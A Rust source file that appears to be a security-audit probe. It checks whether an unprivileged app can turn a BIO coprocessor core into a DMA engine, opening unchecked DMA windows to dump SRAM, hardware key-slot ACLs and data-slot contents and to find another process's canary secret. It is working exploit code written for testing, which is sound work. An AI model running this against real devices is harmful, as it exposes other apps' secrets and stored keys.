//! Day-1 check #3: can an app use a BIO core as a DMA engine to read memory it doesn't own?
//!
//! The app asks the hal-service for an ordinary BIO core and FIFOs, loads a small program
//! that reads physical addresses, and asks the hal-service to open DMA windows over SRAM and
//! the RRAM data-slot area. The hal-service does not check who asks (bio_hw.rs
//! setup_dma_windows). All accesses are reads; nothing outside the probe is written.
//!
//! On exit the windows are pointed at a single page of the NULL region, because the API has
//! no way to close a window. A reboot restores the reset state.

use std::time::{Duration, Instant};

use bao1x_api::bio::*;
use bao1x_api::bio_code;
use bao1x_api::bio_resources::*;
use bao1x_api::{ACRAM_DATASLOT_START, DATA_SLOT_START, DataSlotAccess};
use bao1x_hal::bio::{Bio, CoreCsr};
use utralib::utra::bio_bdma;
use utralib::*;

use crate::{Hit, Report, say};

const SRAM_START: u32 = HW_SRAM_MEM as u32;
const SRAM_END: u32 = (HW_SRAM_MEM + HW_SRAM_MEM_LEN) as u32;
const SLOT_AREA_START: u32 = ACRAM_DATASLOT_START as u32;
const SLOT_AREA_END: u32 = 0x603F_0000;
const APP_SLOT_FIRST: usize = 384;
const APP_SLOT_LAST: usize = 1919;
const MODE_DUMP: u32 = 0;
const MODE_SEARCH: u32 = 1;

// Requests arrive on FIFO1 as four words: mode, start, end (exclusive), needle.
//   dump:   push every word in [start, end) to FIFO2
//   search: push the address of every word equal to needle, then a 0 terminator
// FIFO0 is taken by dabao-console's BIO loader, FIFO3 by captouch.
#[rustfmt::skip]
bio_code!(probe_dma_code, PROBE_DMA_START, PROBE_DMA_END,
  "10:",
    "mv a0, x17",        // mode
    "mv a1, x17",        // start
    "mv a2, x17",        // end
    "mv a3, x17",        // needle
    "bne a0, x0, 20f",
  "30:",                 // dump
    "lw t0, 0(a1)",
    "mv x18, t0",
    "addi a1, a1, 4",
    "bne a1, a2, 30b",
    "j 10b",
  "20:",                 // search
    "lw t0, 0(a1)",
    "bne t0, a3, 21f",
    "mv x18, a1",
  "21:",
    "addi a1, a1, 4",
    "bne a1, a2, 20b",
    "mv x18, x0",
    "j 10b"
);

struct Engine {
    bio: Bio,
    grant: ResourceGrant,
    // handles must outlive the CSR views made from them
    _tx_handle: CoreHandle,
    _rx_handle: CoreHandle,
    tx: CoreCsr,
    rx: CoreCsr,
}

impl Engine {
    fn new(r: &mut Report) -> Option<Self> {
        let mut bio = Bio::new();
        let spec = ResourceSpec {
            claimer: "tiffin-probe".to_string(),
            cores: vec![CoreRequirement::Any],
            fifos: vec![Fifo::Fifo1, Fifo::Fifo2],
            static_pins: vec![],
            dynamic_pin_count: 0,
        };
        let grant = match bio.claim_resources(&spec) {
            Ok(g) => g,
            Err(e) => {
                say!(r, "  claim BIO core + FIFO1/2: refused ({:?})", e);
                return None;
            }
        };
        say!(r, "  claim BIO core + FIFO1/2: granted core {:?}", grant.cores[0]);
        let config = CoreConfig { clock_mode: ClockMode::TargetFreqInt(10_000_000) };
        if let Err(e) = bio.init_core(grant.cores[0], probe_dma_code(), config) {
            say!(r, "  load BIO program: refused ({:?})", e);
            bio.release_resources(grant.grant_id).ok();
            return None;
        }
        say!(r, "  load BIO program ({} bytes): accepted", probe_dma_code().0.len());
        bio.set_core_run_state(&grant, true);
        let tx_handle = unsafe { bio.get_core_handle(Fifo::Fifo1) }.ok().flatten();
        let rx_handle = unsafe { bio.get_core_handle(Fifo::Fifo2) }.ok().flatten();
        let (Some(tx_handle), Some(rx_handle)) = (tx_handle, rx_handle) else {
            say!(r, "  FIFO handles: not granted");
            bio.de_init_core(grant.cores[0]).ok();
            bio.release_resources(grant.grant_id).ok();
            return None;
        };
        let tx = CoreCsr::from_handle(&tx_handle);
        let rx = CoreCsr::from_handle(&rx_handle);
        Some(Self { bio, grant, _tx_handle: tx_handle, _rx_handle: rx_handle, tx, rx })
    }

    fn request(&mut self, mode: u32, start: u32, end: u32, needle: u32) {
        for w in [mode, start, end, needle] {
            self.tx.csr.wo(bio_bdma::SFR_TXF1, w);
        }
    }

    fn pop(&mut self, deadline: Instant) -> Option<u32> {
        while self.rx.csr.rf(bio_bdma::SFR_FLEVEL_PCLK_REGFIFO_LEVEL2) == 0 {
            if Instant::now() > deadline {
                return None;
            }
            std::hint::spin_loop();
        }
        Some(self.rx.csr.r(bio_bdma::SFR_RXF2))
    }

    /// Reads `n` words at physical `addr` through the BIO core.
    fn dump(&mut self, addr: u32, n: usize) -> Option<Vec<u32>> {
        self.request(MODE_DUMP, addr, addr + 4 * n as u32, 0);
        let deadline = Instant::now() + Duration::from_millis(200);
        (0..n).map(|_| self.pop(deadline)).collect()
    }

    /// Returns every word-aligned address in [start, end) holding `needle`.
    fn search(&mut self, start: u32, end: u32, needle: u32) -> Option<Vec<u32>> {
        self.request(MODE_SEARCH, start, end, needle);
        let deadline = Instant::now() + Duration::from_secs(3);
        let mut hits = Vec::new();
        loop {
            match self.pop(deadline)? {
                0 => return Some(hits),
                a => hits.push(a),
            }
        }
    }

    fn set_windows(&mut self, windows: [Option<(u32, u32)>; 4]) -> Result<(), BioError> {
        let mut w = DmaFilterWindows { windows: [None; 4] };
        for (i, win) in windows.iter().enumerate() {
            if let Some((start, end)) = win {
                // the filter registers take page numbers: base page and length in pages
                w.windows[i] = Some(DmaWindow {
                    base: start >> 12,
                    bounds: core::num::NonZeroU32::new((end - start) >> 12).unwrap(),
                });
            }
        }
        self.bio.setup_dma_windows(w)
    }
}

impl Drop for Engine {
    fn drop(&mut self) {
        self.bio.set_core_run_state(&self.grant, false);
        self.bio.de_init_core(self.grant.cores[0]).ok();
        self.bio.release_resources(self.grant.grant_id).ok();
    }
}

fn hex(words: &Option<Vec<u32>>) -> String {
    match words {
        Some(w) => w.iter().map(|x| format!("{:08x}", x)).collect::<Vec<_>>().join(" "),
        None => "timeout".to_string(),
    }
}

fn acl(word: u32) -> String {
    let a = DataSlotAccess::new_with_raw_value(word);
    format!("raw={:08x} partition={:?} rw={:?}", word, a.get_partition_access(), a.get_rw_permissions())
}

pub fn run(r: &mut Report, needle: u32) {
    say!(r, "== bio: BIO core as a DMA engine ==");
    let Some(mut e) = Engine::new(r) else { return };

    // what a filtered read returns, before this app asks for any window. If an earlier probe
    // run opened windows, they are still open: reboot for a clean baseline.
    let boot0 = HW_RERAM_MEM as u32;
    let before_sram = e.dump(SRAM_START, 4);
    let before_rram = e.dump(boot0, 4);
    say!(r, "  before windows: SRAM {:08x}: {}", SRAM_START, hex(&before_sram));
    say!(r, "  before windows: RRAM {:08x}: {}", boot0, hex(&before_rram));

    let opened = e.set_windows([
        Some((SRAM_START, SRAM_END)),
        Some((SLOT_AREA_START, SLOT_AREA_END)),
        Some((boot0, boot0 + 0x1000)),
        None,
    ]);
    say!(r, "  ask hal-service for DMA windows over all SRAM + RRAM slot area: {:?}", opened);

    let after_sram = e.dump(SRAM_START, 4);
    let after_rram = e.dump(boot0, 4);
    say!(r, "  after windows:  SRAM {:08x}: {}", SRAM_START, hex(&after_sram));
    say!(r, "  after windows:  RRAM {:08x}: {}", boot0, hex(&after_rram));
    let changed = before_sram != after_sram || before_rram != after_rram;
    say!(r, "  window request changed what BIO reads: {}", if changed { "YES" } else { "no" });

    // hardware ACLs of the app-key data slots (one u32 per slot), and the slot contents
    for slot in [APP_SLOT_FIRST, APP_SLOT_FIRST + 2, APP_SLOT_LAST] {
        let a = (ACRAM_DATASLOT_START + slot * 4) as u32;
        match e.dump(a, 1) {
            Some(w) => say!(r, "  ACL slot {:4} @{:08x}: {}", slot, a, acl(w[0])),
            None => say!(r, "  ACL slot {:4} @{:08x}: timeout", slot, a),
        }
        let d = (DATA_SLOT_START + slot * 32) as u32;
        say!(r, "  data slot {:4} @{:08x}: {}", slot, d, hex(&e.dump(d, 8)));
    }

    // cross-process read: the console holds a random 32-byte canary in its own heap and gave
    // us only its first word. Return every SRAM location holding that word plus the 32 bytes
    // there; the console checks whether its secret is among them.
    if needle != 0 {
        let t = Instant::now();
        match e.search(SRAM_START, SRAM_END, needle) {
            Some(addrs) => {
                say!(
                    r,
                    "  searched 2 MiB SRAM for the canary's first word in {} ms: {} hits",
                    t.elapsed().as_millis(),
                    addrs.len()
                );
                for a in addrs.iter().take(crate::MAX_HITS) {
                    let words = e.dump(*a, 8);
                    if let Some(w) = &words {
                        let mut h = Hit { addr: *a, words: [0; 8] };
                        h.words.copy_from_slice(w);
                        r.hits.push(h);
                    }
                    say!(r, "    hit {:08x}: {}", a, hex(&words));
                }
            }
            None => say!(r, "  SRAM search: timeout"),
        }
    }

    // there is no "close window" call: park all three on one NULL-region page
    let null = HW_NULL_MEM as u32;
    let page = Some((null, null + 0x1000));
    let parked = e.set_windows([page, page, page, None]);
    say!(r, "  windows parked on NULL page: {:?}", parked);
}
